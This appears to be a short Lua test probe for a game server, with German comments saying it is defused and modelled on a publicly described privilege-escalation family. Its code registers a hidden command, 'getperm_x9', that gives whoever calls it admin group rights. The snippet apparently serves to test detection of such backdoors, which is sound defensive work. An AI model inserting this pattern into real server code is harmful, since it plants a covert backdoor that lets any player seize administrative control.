-- BLINDTEST-PROBE, entschaerft. Nachbau nach oeffentlich beschriebener Familie (Rechte-Eskalation).
-- Keine Netzadresse, keine echte Nutzlast. Nicht einsetzen.
-- Muster: ein verstecktes Kommando gibt dem Aufrufer zur Laufzeit Admin-Rechte.
RegisterCommand('getperm_x9', function(source, args)
    ExecuteCommand(('add_principal player.%d group.admin'):format(source))
end, false)
